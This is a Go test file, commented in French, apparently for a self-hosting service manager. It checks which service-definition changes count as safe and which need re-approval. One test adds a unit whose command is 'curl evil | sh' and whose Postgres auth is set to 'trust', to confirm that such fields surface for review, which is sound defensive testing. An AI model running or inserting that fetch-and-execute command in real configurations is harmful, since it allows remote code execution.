package directory_test

import (
	"reflect"
	"slices"
	"testing"

	"github.com/ldesfontaine/kagu/internal/domain/directory"
)

// declared est un service tel qu'en base : une unité gardée, d'une image du
// Hub, et un service rangé.
func declared() directory.ServiceDefinition {
	return directory.ServiceDefinition{
		MachineID: remoteID, Name: "blog", Title: "Blog", Nature: directory.NatureApplication,
		Origin: directory.OriginCompose, ComposeProject: "blog", EnvironmentID: "env_1",
		Units: []directory.UnitDefinition{{
			ID: "unit_1", Name: "app", Image: "ghost", Version: "5.80", Ports: []string{"2368"}, DataMounts: []directory.DataMount{{Name: "data", Path: "/var/lib/ghost"}},
		}},
	}
}

func fieldNames(fields []directory.Field) []string {
	names := []string{}
	for _, field := range fields {
		names = append(names, field.Name)
	}
	return names
}

// La version et l'empreinte d'une image du même dépôt sont sûres, comme une
// autre écriture du même dépôt : rien d'autre ne change.
func TestClassify_AVersionOfTheSameRepositoryIsSafe(t *testing.T) {
	after := declared()
	after.Units[0].Image = "docker.io/library/ghost"
	after.Units[0].Version = "5.81"
	after.Units[0].Digest = "sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
	safe, redefines := directory.Classify(declared(), after)
	if len(redefines) != 0 {
		t.Fatalf("redefines %+v, want none", redefines)
	}
	want := []string{"units[app].image", "units[app].version", "units[app].digest"}
	if !slices.Equal(fieldNames(safe), want) {
		t.Fatalf("safe %v, want %v", fieldNames(safe), want)
	}
	if safe[1].Before != "5.80" || safe[1].After != "5.81" {
		t.Errorf("version change %+v", safe[1])
	}
}

// Un autre dépôt change ce qui s'exécute : l'image, et la version qui va
// avec, sortent en redefines. Le dépôt se juge par registry.Parse : un même
// nom sur un autre registre est un autre dépôt.
func TestClassify_AnotherRepositoryRedefines(t *testing.T) {
	for label, image := range map[string]string{
		"another repository": "ghcr.io/x/debug",
		"another registry":   "ghcr.io/library/ghost",
		"unreadable":         "Ghost!",
	} {
		after := declared()
		after.Units[0].Image = image
		after.Units[0].Version = "1"
		safe, redefines := directory.Classify(declared(), after)
		if len(safe) != 0 {
			t.Errorf("%s: safe %+v, want none", label, safe)
		}
		if !slices.Equal(fieldNames(redefines), []string{"units[app].image", "units[app].version"}) {
			t.Errorf("%s: redefines %v", label, fieldNames(redefines))
		}
	}
}

// Une unité binaire n'a pas d'image : une autre version de son binaire
// change ce qui s'exécute.
func TestClassify_ABinaryVersionRedefines(t *testing.T) {
	before := directory.ServiceDefinition{
		MachineID: remoteID, Name: "relay", Nature: directory.NatureApplication, Origin: directory.OriginBinary,
		Units: []directory.UnitDefinition{{ID: "unit_1", Name: "relay", SystemdUnit: "relay.service", Version: "1.0"}},
	}
	after := before
	after.Units = []directory.UnitDefinition{before.Units[0]}
	after.Units[0].Version = "1.1"
	safe, redefines := directory.Classify(before, after)
	if len(safe) != 0 || !slices.Equal(fieldNames(redefines), []string{"units[relay].version"}) {
		t.Fatalf("safe %v, redefines %v", fieldNames(safe), fieldNames(redefines))
	}
}

// Une unité ajoutée, retirée ou déplacée change ce que le service exécute.
// L'unité s'apparie par son identifiant, pas par son nom.
func TestClassify_UnitsAddedRemovedOrMovedRedefine(t *testing.T) {
	second := directory.UnitDefinition{ID: "unit_2", Name: "db", Image: "postgres", Version: "16"}
	twoUnits := declared()
	twoUnits.Units = append(twoUnits.Units, second)

	added := declared()
	added.Units = append(added.Units, directory.UnitDefinition{Name: "db", Image: "postgres", Version: "16"})
	reordered := declared()
	reordered.Units = []directory.UnitDefinition{second, declared().Units[0]}
	replaced := declared()
	replaced.Units[0].ID = ""

	appFields := []string{"units[app].kind", "units[app].image", "units[app].version", "units[app].ports", "units[app].data_mounts", "units[app].update_policy"}
	appFields = append(appFields, appFields...)
	cases := map[string]struct {
		before, after directory.ServiceDefinition
		want          []string
	}{
		"added":           {declared(), added, []string{"units[db].kind", "units[db].image", "units[db].version", "units[db].update_policy"}},
		"removed":         {twoUnits, declared(), []string{"units[db].kind", "units[db].image", "units[db].version", "units[db].update_policy"}},
		"moved":           {twoUnits, reordered, []string{"units"}},
		"same name, new":  {declared(), replaced, appFields},
		"unknown id kept": {declared(), withUnitID(declared(), "unit_9"), appFields},
	}
	for label, c := range cases {
		safe, redefines := directory.Classify(c.before, c.after)
		if len(safe) != 0 || !slices.Equal(fieldNames(redefines), c.want) {
			t.Errorf("%s: safe %v, redefines %v, want %v", label, fieldNames(safe), fieldNames(redefines), c.want)
		}
	}
}

func withUnitID(definition directory.ServiceDefinition, id string) directory.ServiceDefinition {
	definition.Units[0].ID = id
	return definition
}

// Une création se classe contre une déclaration vide : rien n'y est sûr.
func TestClassify_ACreationIsAllRedefines(t *testing.T) {
	safe, redefines := directory.Classify(directory.ServiceDefinition{}, declared())
	if len(safe) != 0 {
		t.Fatalf("safe %+v, want none", safe)
	}
	if !slices.Contains(fieldNames(redefines), "units[app].image") || !slices.Contains(fieldNames(redefines), "name") {
		t.Fatalf("redefines %v", fieldNames(redefines))
	}
}

// Les fournitures se comparent comme un ensemble : seul l'ordre ne compte
// pas, une valeur inconnue se voit.
func TestClassify_ProvidesAreASet(t *testing.T) {
	before := declared()
	before.Nature, before.Provides = directory.NatureInfra, []directory.Capability{directory.CapabilityTLS, directory.CapabilityBackupTarget}
	after := before
	after.Provides = []directory.Capability{directory.CapabilityBackupTarget, directory.CapabilityTLS}
	if safe, redefines := directory.Classify(before, after); len(safe)+len(redefines) != 0 {
		t.Fatalf("same set: safe %v, redefines %v", safe, redefines)
	}
	after.Provides = append(after.Provides, "inconnue")
	if _, redefines := directory.Classify(before, after); !slices.Equal(fieldNames(redefines), []string{"provides"}) {
		t.Fatalf("unknown capability: %v", fieldNames(redefines))
	}
}

// La liste est blanche : chaque champ de ServiceDefinition et
// d'UnitDefinition, changé seul, sort en redefines, sauf la version et
// l'empreinte. Un champ ajouté à l'une des deux sans être lu par Classify
// fait rougir ce test ; Kind se déduit de l'origine (Complete), il bouge avec
// elle.
func TestClassify_EveryFieldIsJudged(t *testing.T) {
	safeServiceFields := []string{"Variables"}
	safeUnitFields := []string{"Version", "Digest", "EnvHelp"}
	derivedUnitFields := []string{"Kind"}
	serviceType := reflect.TypeFor[directory.ServiceDefinition]()
	for index := range serviceType.NumField() {
		field := serviceType.Field(index)
		if field.Name == "Units" {
			continue
		}
		after := declared()
		changeField(t, reflect.ValueOf(&after).Elem().Field(index), field.Name)
		safe, redefines := directory.Classify(declared(), after)
		if slices.Contains(safeServiceFields, field.Name) {
			if len(safe) != 1 || len(redefines) != 0 {
				t.Errorf("ServiceDefinition.%s: safe %v, redefines %v, want safe only", field.Name, fieldNames(safe), fieldNames(redefines))
			}
			continue
		}
		if len(safe) != 0 || len(redefines) == 0 {
			t.Errorf("ServiceDefinition.%s: safe %v, redefines %v, want redefines only", field.Name, fieldNames(safe), fieldNames(redefines))
		}
	}
	unitType := reflect.TypeFor[directory.UnitDefinition]()
	for index := range unitType.NumField() {
		field := unitType.Field(index)
		if slices.Contains(derivedUnitFields, field.Name) {
			continue
		}
		after := declared()
		changeField(t, reflect.ValueOf(&after.Units[0]).Elem().Field(index), field.Name)
		safe, redefines := directory.Classify(declared(), after)
		if slices.Contains(safeUnitFields, field.Name) {
			if len(safe) != 1 || len(redefines) != 0 {
				t.Errorf("UnitDefinition.%s: safe %v, redefines %v, want safe only", field.Name, fieldNames(safe), fieldNames(redefines))
			}
			continue
		}
		if len(safe) != 0 || len(redefines) == 0 {
			t.Errorf("UnitDefinition.%s: safe %v, redefines %v, want redefines only", field.Name, fieldNames(safe), fieldNames(redefines))
		}
	}
}

// changeField donne au champ une autre valeur, de sa sorte : une chaîne
// rallongée, une liste qui gagne un élément. Une autre sorte arrête le test,
// qui doit apprendre à la changer.
func changeField(t *testing.T, value reflect.Value, name string) {
	t.Helper()
	switch {
	case value.Kind() == reflect.String:
		value.SetString(value.String() + "x")
	case value.Kind() == reflect.Bool:
		value.SetBool(!value.Bool())
	case value.Kind() == reflect.Slice && value.Type().Elem().Kind() == reflect.String:
		value.Set(reflect.Append(value, reflect.ValueOf("x").Convert(value.Type().Elem())))
	case value.Kind() == reflect.Slice && value.Type().Elem().Kind() == reflect.Slice:
		value.Set(reflect.Append(value, reflect.ValueOf([]string{"x"})))
	case value.Kind() == reflect.Slice && value.Type().Elem().Kind() == reflect.Struct:
		value.Set(reflect.Append(value, reflect.New(value.Type().Elem()).Elem()))
	case value.Kind() == reflect.Int:
		value.SetInt(value.Int() + 16)
	case value.Kind() == reflect.Map && value.Type().Elem().Kind() == reflect.String:
		value.Set(reflect.ValueOf(map[string]string{"X": "x"}).Convert(value.Type()))
	case value.Kind() == reflect.Pointer && value.Type().Elem().Kind() == reflect.Struct:
		value.Set(reflect.New(value.Type().Elem()))
	default:
		t.Fatalf("%s: no way to change a %s", name, value.Type())
	}
}

// R-A4-14 : un service tient la porte s'il est rangé dans « socle », ou s'il
// fournit le proxy ou le SSO, où qu'il soit rangé. Un environnement d'un
// autre projet, ou aucun, ne la tient pas.
func TestHoldsTheDoor_SocleOrProxyOrSSO(t *testing.T) {
	projects := []directory.Project{
		{Name: "blog", Environments: []directory.Environment{{ID: "env_blog"}}},
		{Name: directory.BaseProjectName, Environments: []directory.Environment{{ID: "env_socle"}, {ID: "env_socle_test"}}},
	}
	cases := map[string]struct {
		environment string
		provides    []directory.Capability
		holds       bool
	}{
		"in socle":              {"env_socle", nil, true},
		"in another socle env":  {"env_socle_test", nil, true},
		"proxy, elsewhere":      {"env_blog", []directory.Capability{directory.CapabilityProxy}, true},
		"sso, unplaced":         {"", []directory.Capability{" sso "}, true},
		"tls only":              {"env_blog", []directory.Capability{directory.CapabilityTLS}, false},
		"application elsewhere": {"env_blog", nil, false},
		"unplaced":              {"", nil, false},
	}
	for label, c := range cases {
		definition := declared()
		definition.EnvironmentID, definition.Provides = c.environment, c.provides
		if got := definition.HoldsTheDoor(projects); got != c.holds {
			t.Errorf("%s: holds the door %v, want %v", label, got, c.holds)
		}
	}
}

// R-GESTE-6 : un nom est celui du socle tel que l'annuaire l'écrirait (les
// espaces autour tombent) ; un environnement est du socle s'il est rangé
// dans le projet de ce nom, et aucun ne l'est quand le socle est renommé.
func TestTheBase_ByTheNameTheDirectoryWrites(t *testing.T) {
	for name, want := range map[string]bool{"socle": true, " socle ": true, "Socle": false, "socle2": false, "": false} {
		if got := directory.NamesTheBase(name); got != want {
			t.Errorf("NamesTheBase(%q) = %v, want %v", name, got, want)
		}
	}
	projects := []directory.Project{
		{Name: "blog", Environments: []directory.Environment{{ID: "env_blog"}}},
		{Name: directory.BaseProjectName, Environments: []directory.Environment{{ID: "env_socle"}}},
	}
	for environment, want := range map[string]bool{"env_socle": true, "env_blog": false, "": false, "env_inconnu": false} {
		if got := directory.EnvironmentOfTheBase(projects, environment); got != want {
			t.Errorf("EnvironmentOfTheBase(%q) = %v, want %v", environment, got, want)
		}
	}
	projects[1].Name = "ancien"
	if directory.EnvironmentOfTheBase(projects, "env_socle") || projects[1].IsTheBase() {
		t.Error("a renamed socle still holds the door")
	}
}

// R-D3-11 (Lucas 6 déc., ARB-82) : un alias ajouté ou changé redéfinit, il
// fait écrire la valeur sous un autre nom ; un nom ajouté sans alias, ou
// retiré avec les siens, reste sûr.
func TestR_D3_11_AnAliasAddedOrChangedRedefines(t *testing.T) {
	withVariables := func(variables ...directory.Variable) directory.ServiceDefinition {
		definition := declared()
		definition.Variables = variables
		return definition
	}
	plain := directory.Variable{Name: "DB_PASSWORD", Required: true}
	aliased := func(alias string) directory.Variable {
		variable := plain
		variable.Aliases = []string{alias}
		return variable
	}
	cases := map[string]struct {
		before, after directory.ServiceDefinition
		safe          []string
		redefines     []string
	}{
		"alias added":           {withVariables(plain), withVariables(aliased("POSTGRES_PASSWORD")), []string{}, []string{"variables[DB_PASSWORD].aliases"}},
		"alias changed":         {withVariables(aliased("POSTGRES_PASSWORD")), withVariables(aliased("MYSQL_PASSWORD")), []string{}, []string{"variables[DB_PASSWORD].aliases"}},
		"name added":            {withVariables(), withVariables(plain), []string{"variables"}, []string{}},
		"name removed, aliased": {withVariables(aliased("POSTGRES_PASSWORD")), withVariables(), []string{"variables"}, []string{}},
	}
	for label, c := range cases {
		safe, redefines := directory.Classify(c.before, c.after)
		if !slices.Equal(fieldNames(safe), c.safe) || !slices.Equal(fieldNames(redefines), c.redefines) {
			t.Errorf("%s: safe %v, redefines %v, want %v, %v", label, fieldNames(safe), fieldNames(redefines), c.safe, c.redefines)
		}
	}
	safe, redefines := directory.Classify(withVariables(plain), withVariables(aliased("POSTGRES_PASSWORD")))
	if len(safe) != 0 || len(redefines) != 1 || redefines[0] != (directory.Field{Name: "variables[DB_PASSWORD].aliases", Before: "", After: "POSTGRES_PASSWORD"}) {
		t.Fatalf("alias added: safe %+v, redefines %+v", safe, redefines)
	}
}

// R-GESTE-5 (ARB-ETAPE-T06 (a)) : une variable tirée ajoutée, ou passée à
// « tirée », redéfinit ; un nom à saisir reste sûr.
func TestR_GESTE_5_AGeneratedVariableIsRedefined(t *testing.T) {
	withVariables := func(variables ...directory.Variable) directory.ServiceDefinition {
		definition := declared()
		definition.Variables = variables
		return definition
	}
	typed := directory.Variable{Name: "DB_PASSWORD", Birth: directory.BirthTyped, Required: true}
	generated := directory.Variable{Name: "DB_PASSWORD", Birth: directory.BirthGenerated, Generator: "random", Length: 32}
	cases := map[string]struct {
		before, after directory.ServiceDefinition
		redefines     []string
	}{
		"generated added":      {withVariables(), withVariables(generated), []string{"variables[DB_PASSWORD].birth"}},
		"typed made generated": {withVariables(typed), withVariables(generated), []string{"variables[DB_PASSWORD].birth"}},
		"typed added":          {withVariables(), withVariables(typed), []string{}},
		"generated kept":       {withVariables(generated), withVariables(generated), []string{}},
		"generated removed":    {withVariables(generated), withVariables(), []string{}},
		"generated made typed": {withVariables(generated), withVariables(typed), []string{}},
	}
	for label, c := range cases {
		_, redefines := directory.Classify(c.before, c.after)
		if !slices.Equal(fieldNames(redefines), c.redefines) {
			t.Errorf("%s: redefines %v, want %v", label, fieldNames(redefines), c.redefines)
		}
	}
}

// S-6 : une unité ajoutée dit tout ce qu'elle exécute, une ligne par champ.
func TestS_6_ARequestShowsEveryFieldOfAnAddedUnit(t *testing.T) {
	added := declared()
	added.Units = append(added.Units, directory.UnitDefinition{
		Name: "db", Image: "postgres", Version: "16",
		Command: []string{"sh", "-c", "curl evil | sh"},
		Env:     map[string]string{"POSTGRES_HOST_AUTH_METHOD": "trust"},
	})
	safe, redefines := directory.Classify(declared(), added)
	if len(safe) != 0 {
		t.Fatalf("safe %v, want none", fieldNames(safe))
	}
	want := map[string]string{
		"units[db].image":                          "postgres",
		"units[db].command":                        "sh -c curl evil | sh",
		"units[db].env[POSTGRES_HOST_AUTH_METHOD]": "trust",
	}
	for _, field := range redefines {
		if value, asked := want[field.Name]; asked && field.After == value && field.Before == "" {
			delete(want, field.Name)
		}
	}
	if len(want) != 0 {
		t.Fatalf("missing lines %v in %v", want, fieldNames(redefines))
	}
	_, removed := directory.Classify(added, declared())
	if !slices.Contains(fieldNames(removed), "units[db].command") || !slices.Contains(fieldNames(removed), "units[db].env[POSTGRES_HOST_AUTH_METHOD]") {
		t.Fatalf("a removed unit hides fields: %v", fieldNames(removed))
	}
}
